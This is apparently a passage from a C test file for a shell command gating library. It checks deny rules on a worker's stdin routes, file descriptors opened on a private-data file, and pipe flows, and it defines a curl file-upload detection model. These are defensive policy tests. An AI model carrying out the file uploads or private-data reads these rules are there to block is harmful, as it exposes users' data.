#include "depgraph_test_workspace.h"
#include "shell_flow.h"
#include "shellgate.h"
#include "test_sg_failures.h"
#include "test_source_scans.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define CHECK(condition)                                                       \
  do {                                                                         \
    if (!(condition)) {                                                        \
      fprintf(stderr, "%s:%d: %s\n", __FILE__, __LINE__, #condition);          \
      exit(EXIT_FAILURE);                                                      \
    }                                                                          \
  } while (0)

static shell_dep_graph_t graph;
static sg_result_t result;

static sg_effect_result_t check_with_limits(sg_gate_t *gate, const char *source,
                                            const shell_dep_limits_t *limits,
                                            sg_effect_status_t expected,
                                            sg_verdict_t verdict, uint64_t id) {
  size_t n = strlen(source);
  CHECK(shell_dep_graph_parse(source, n, "/project", limits, &graph) ==
        SHELL_DEP_OK);
  sg_effect_result_t borrowed;
  size_t parses =
      shellsplit_test_metadata_work(SHELLSPLIT_TEST_WORK_PROCESS_STRICT_PARSE);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &borrowed) ==
        SG_OK);
  CHECK(shellsplit_test_metadata_work(
            SHELLSPLIT_TEST_WORK_PROCESS_STRICT_PARSE) == parses);
  if (borrowed.status != expected ||
      (expected != SG_EFFECT_NO_MATCH &&
       (borrowed.verdict != verdict || borrowed.rule_id != id)))
    fprintf(stderr,
            "unexpected borrow result for %s: status=%d verdict=%d rule=%llu\n",
            source, borrowed.status, borrowed.verdict,
            (unsigned long long)borrowed.rule_id);
  CHECK(borrowed.status == expected);
  if (expected != SG_EFFECT_NO_MATCH) {
    CHECK(borrowed.verdict == verdict && borrowed.rule_id == id);
    CHECK(borrowed.first_owner < graph.node_count);
    CHECK(borrowed.first_edge == UINT32_MAX ||
          borrowed.first_edge < graph.edge_count);
    CHECK(borrowed.second_owner == UINT32_MAX ||
          borrowed.second_owner < graph.node_count);
    CHECK(borrowed.second_edge == UINT32_MAX ||
          borrowed.second_edge < graph.edge_count);
  }

  size_t size = sg_gate_evaluate_size_hint(n);
  char *buffer = malloc(size);
  CHECK(buffer);
  CHECK(sg_gate_evaluate(gate, source, n, buffer, size, &result) == SG_OK);
  if (result.effect.status != borrowed.status)
    fprintf(stderr, "effect status on %s: source %d, borrowed %d\n", source,
            result.effect.status, borrowed.status);
  CHECK(result.effect.status == borrowed.status);
  if (expected != SG_EFFECT_NO_MATCH) {
    CHECK(result.effect.rule_id == id && result.effect.verdict == verdict);
    CHECK(result.verdict == verdict);
    for (uint32_t i = 0; i < result.output_count; ++i)
      CHECK(result.outputs[i].verdict == verdict);
  }
  free(buffer);
  return borrowed;
}

static sg_effect_result_t check(sg_gate_t *gate, const char *source,
                                sg_effect_status_t expected,
                                sg_verdict_t verdict, uint64_t id) {
  return check_with_limits(gate, source, NULL, expected, verdict, id);
}

static void add_command_pattern(st_policy_t *policy, const char *cpl) {
  st_netpattern_t pattern = {0};
  CHECK(st_netpattern_from_cpl_owned(cpl, &pattern) == ST_OK);
  CHECK(st_policy_add_netpattern_view(
            policy, (st_netpattern_view_t){pattern.data, pattern.length}) ==
        ST_OK);
  st_netpattern_free(&pattern);
}

static st_policy_t *command_policy(const char *cpl) {
  st_policy_ctx_t *context = st_policy_ctx_new();
  CHECK(context);
  st_policy_t *policy = st_policy_new(context);
  st_policy_ctx_release(context);
  CHECK(policy);
  add_command_pattern(policy, cpl);
  return policy;
}

#define OPERAND_TEXT(literal) {literal, sizeof(literal) - 1}

static sg_effect_operand_model_t upload_model(const st_policy_t *policy) {
  return (sg_effect_operand_model_t){.shape_policy = policy,
                                     .command = OPERAND_TEXT("curl"),
                                     .file_prefix = OPERAND_TEXT("@"),
                                     .no_file = OPERAND_TEXT("@-"),
                                     .argument = 3};
}

static sg_effect_operand_model_t mode_model(const st_policy_t *policy) {
  return (sg_effect_operand_model_t){.shape_policy = policy,
                                     .command = OPERAND_TEXT("chmod"),
                                     .unresolved_prefix = OPERAND_TEXT("-"),
                                     .from_end = true};
}

static void test_explicit_launch_stdin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("worker --batch");
  add_command_pattern(commands, "producer");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "exit 1");
  st_policy_t *worker = command_policy("worker --batch");
  add_command_pattern(commands, "command worker --batch");
  add_command_pattern(worker, "command worker --batch");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_rule_t rule = {
      .id = 701,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_EXPLICIT,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  const char *const covered[] = {
      "( worker --batch ) <params",   "( { command worker --batch; } ) <params",
      "worker --batch <params",       "worker --batch </dev/null",
      "worker --batch 3<params 0<&3", "{ worker --batch; } <params",
      "producer | worker --batch",    "producer >sink | worker --batch",
      "exit 0; worker --batch",       "probe",
  };
  for (size_t i = 0; i < sizeof covered / sizeof *covered; ++i)
    check_with_limits(gate, covered[i], &limits, SG_EFFECT_NO_MATCH, 0, 0);
  const char *const unproved[] = {
      "worker --batch",
      "( worker --batch )",
      "( worker --batch <params 0<&- )",
      "worker --batch 0<&-",
      "producer | worker --batch 0<&-",
  };
  for (size_t i = 0; i < sizeof unproved / sizeof *unproved; ++i) {
    check_with_limits(gate, unproved[i], &limits, SG_EFFECT_MATCH,
                      SG_VERDICT_DENY, 701);
    CHECK(sg_result_deciding_policy(&result).effect_rule_id == 701);
  }
  check_with_limits(gate, "worker --batch <\"$path\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 701);
  check_with_limits(gate,
                    "if probe; then exec <left || exit 1; fi; worker --batch",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 701);
  check_with_limits(gate,
                    "if probe; then exec <left || exit 1; "
                    "else exec <right || exit 1; fi; worker --batch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( worker --batch ) <\"$path\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 701);
  const char no_capture[] = "worker --batch <params";
  CHECK(shell_dep_graph_parse(no_capture, sizeof no_capture - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 701);
  const sg_effect_rule_t together[] = {
      rule,
      {.id = 702,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_RESTRICT_ON_MATCH,
       .first = {.kind = SG_EFFECT_AUX_FD_HAS_FILE,
                 .path = "/project/private-data",
                 .path_length = sizeof("/project/private-data") - 1u,
                 .owner_policy = worker}},
  };
  limits.capture_launch_fds = true;
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check_with_limits(gate, "worker --batch <params 3<private-data", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate, "worker --batch <params 3<public-data", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 3<public-data", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check_with_limits(gate, "{ [[ -n yes ]] | worker --batch 3<private-data; }",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate, "{ [[ -n yes ]] | worker --batch 3<public-data; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch 3<public-data | [[ -n yes ]]; }",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  check_with_limits(
      gate, "{ [[ -n yes ]] | worker --batch 3<public-data; } 3<private-data",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( [[ -n yes ]] | worker --batch 3<public-data )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( worker --batch 3<public-data | [[ -n yes ]] )",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  check_with_limits(gate,
                    "( [[ -n yes ]] | worker --batch 3<private-data 3<&- )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( [[ -n yes ]] | worker --batch 3<private-data )",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = "/project/params";
  invalid.first.path_length = sizeof("/project/params") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "worker --batch <params 3<private-data", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate, "command worker --batch <params 3<private-data",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate, "command worker --batch <params 3<public-data",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "command worker --batch <params 3<private-data 3<&-",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_HERESTRING) == SG_OK);
  check_with_limits(gate,
                    "command worker --batch 8<<<data 0<&8- 8<private-data",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate,
                    "command worker --batch 8<private-data 0<&8- 8<<<data",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ command worker --batch; } <params 3<private-data",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(
      gate, "{ command worker --batch 3<public-data; } <params 3<private-data",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  /* A policy selects the exact wrapped invocation; the launch evidence
   * comes from its standalone search certificate. */
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "command worker --batch <params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "command worker --batch <<<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "command worker --batch <<<params 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  check_with_limits(gate, "command worker --batch 0>receipt", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  check_with_limits(gate, "command worker --batch <\"$path\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 701);
  check_with_limits(gate, "producer | command worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "false && command worker --batch 8<private-data",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~(SHELL_FEAT_CONDITIONALS |
                                            SHELL_FEAT_HERESTRING)) == SG_OK);
  check_with_limits(gate, "[[ a == a ]] | command worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "command worker --batch | [[ a == a ]]", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  check_with_limits(gate, "[[ a == a ]] | command worker --batch <params",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | command worker --batch <<<params",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "[[ a == a ]] | command worker --batch <<<params 0<&-",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check_with_limits(gate,
                    "[[ a == a ]] | command worker --batch 3<private-data",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate,
                    "[[ a == a ]] | command worker --batch 3<private-data 3<&-",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "[[ a == a ]] <params | command worker --batch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "true | [[ a == a ]] | command worker --batch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ [[ a == a ]] | command worker --batch; }", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if [[ a == a ]] | command worker --batch; then probe; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  /* A skipped pipeline whose recipe is absent is still outside the
   * complete control-flow projection. Do not infer proof of absence. */
  check_with_limits(gate, "exit 0; command worker --batch | [[ a == a ]]",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 701);
  check_with_limits(gate, "producer | command worker --batch <<<params",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "producer | command worker --batch <<<params 0<&-",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 701);
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check_with_limits(gate, "producer | command worker --batch 3<private-data",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 702);
  check_with_limits(gate,
                    "producer | command worker --batch 3<private-data 3<&-",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char retained_search[] = "command worker --batch <params";
  CHECK(shell_dep_graph_parse(retained_search, sizeof retained_search - 1u,
                              "/project", NULL, &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 701);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_declared_stdin_classes(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("worker --batch");
  add_command_pattern(commands, "producer");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "cd /elsewhere");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "exit 1");
  add_command_pattern(commands, "command worker --batch");
  st_policy_t *worker = command_policy("worker --batch");
  add_command_pattern(worker, "command worker --batch");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  sg_effect_rule_t rule = {
      .id = 982,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_ROUTES,
                .allowed_stdin_routes = SHELL_DEP_LAUNCH_STDIN_PIPE,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "producer | worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t got =
      check_with_limits(gate, "worker --batch <params", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_FILE);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 982);
  check_with_limits(gate, "producer >sink | worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "producer | worker --batch <params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  got = check_with_limits(gate, "[[ a == a ]] | worker --batch <>params",
                          &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_FILE);
  check_with_limits(gate, "[[ a == a ]] | worker --batch 2<>params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | worker --batch 1<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  got = check_with_limits(gate, "[[ a == a ]] | worker --batch 2<params 0<&2-",
                          &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_FILE);
  got = check_with_limits(gate, "[[ a == a ]] | worker --batch <params 1<&0-",
                          &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_NO_READ);
  got = check_with_limits(gate, "[[ a == a ]] | worker --batch 2<params 0<&2",
                          &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_FILE);
  check_with_limits(gate, "[[ a == a ]] | worker --batch 2<params 1<&2",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  got = check_with_limits(gate,
                          "[[ a == a ]] | worker --batch 2<params 0<&2 2<&-",
                          &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_FILE);
  got = check_with_limits(gate, "[[ a == a ]] | worker --batch <params 0<&-",
                          &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_NO_READ);
  check_with_limits(gate, "[[ a == a ]] | worker --batch 0>sink", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_HERESTRING | SHELL_FEAT_HEREDOC)) == SG_OK);
  rule.first.allowed_stdin_routes = SHELL_DEP_LAUNCH_STDIN_DOCUMENT;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "{ worker --batch; } <<<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } <<'EOF'\nparams\nEOF\n", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 9<<<params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "{ worker --batch; } <<<params; worker --batch",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch <<<params >log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } >log <<<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 9<<<params >log", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 8<<<side <<<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } <<<params 9<<<side", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 8<<<side 9<<<other", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 8<<<params 0<&8-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 8<<<params 9<&8 0<&9 9<&- 8<&-",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 8<<<params 0<&8- 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "{ worker --batch; } 8<<<params 0<&8-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 8<<<params 9<&8 0<&9 9<&- 8<&-",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 8<<<params 0<&8- 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate,
                    "{ worker --batch; } 8<<<params 0<&8-; worker --batch",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 8<<<side 7<&8 <<<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 8<<<side 7<&8 <<<params",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 8<<<side 7<&8 <<<params 0<&-",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(
      gate, "{ worker --batch; } 8<<<side 7<&8 <<<params; worker --batch",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 8<<<params 0<&8- 8<other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 8<params 0<&8- 8<<<other", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "{ worker --batch; } 8<<<params 0<&8- 8<other",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 8<params 0<&8- 8<<<other",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch <<<params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch <params", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  check_with_limits(gate, "producer | worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch <params <<<replacement", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch <<<replacement <params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "producer | worker --batch <<<replacement", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 3<<<params 0<&3 3<&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 3<params 0<&3 3<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch <<<params 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch <<'END'\ntext\nEND\n", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } <<'END'\ntext\nEND\n", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exit 0; worker --batch 3<<<payload", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 3<<<payload", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "exit 0; worker --batch 3<<'END'\ntext\nEND\n",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.allowed_stdin_routes = SHELL_DEP_LAUNCH_STDIN_NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "worker --batch </dev/null", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  rule.first.allowed_stdin_routes = SHELL_DEP_LAUNCH_STDIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "worker --batch </dev/null", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch 2<params 0<&2 2<&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 9<params 8<&9- 0<&8-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 9<params 8<&9- 0<&8- 0<&-",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "{ worker --batch; } 2<params 0<&2-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ worker --batch; } 2<params 0<&2- 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 2<params 0<&2- 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 0<&-", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch 3<params", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  const char missing[] = "worker --batch <params";
  CHECK(shell_dep_graph_parse(missing, sizeof missing - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  sg_effect_result_t absent;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &absent) == SG_OK);
  CHECK(absent.status == SG_EFFECT_UNKNOWN && absent.rule_id == 982);
  check_with_limits(gate, "command worker --batch <params", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker --batch <\"$path\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch </dev/fd/0", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch </dev/stdin", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 982);
  check_with_limits(gate, "worker --batch </dev/tty", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 982);
  check_with_limits(gate,
                    "if probe; then exec <left || exit 1; fi; worker --batch",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 982);
  check_with_limits(gate,
                    "if probe; then exec <left || exit 1; "
                    "else exec <right || exit 1; fi; worker --batch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  const char alternatives[] =
      "if probe; then exec <left || exit 1; "
      "else exec <<<right || exit 1; fi; worker --batch";
  check_with_limits(gate, alternatives, &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 982);
  rule.first.allowed_stdin_routes =
      SHELL_DEP_LAUNCH_STDIN_FILE | SHELL_DEP_LAUNCH_STDIN_DOCUMENT;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, alternatives, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "probe", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exit 0; worker --batch", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "false && worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "true && worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  sg_effect_rule_t stream = {
      .id = 983,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PIPE_STDOUT_ONLY,
      .first = {.kind = SG_EFFECT_PIPE_STDOUT_TO_STDIN,
                .owner_policy = commands,
                .peer_policy = worker},
  };
  rule.first.allowed_stdin_routes = SHELL_DEP_LAUNCH_STDIN_PIPE;
  const sg_effect_rule_t pair[] = {rule, stream};
  CHECK(sg_gate_set_effect_rules(gate, pair, 2) == SG_OK);
  check_with_limits(gate, "producer | worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "producer |& worker --batch", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 983);
  check_with_limits(gate, "worker --batch <params", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  static const uint16_t masks[] = {
      0,
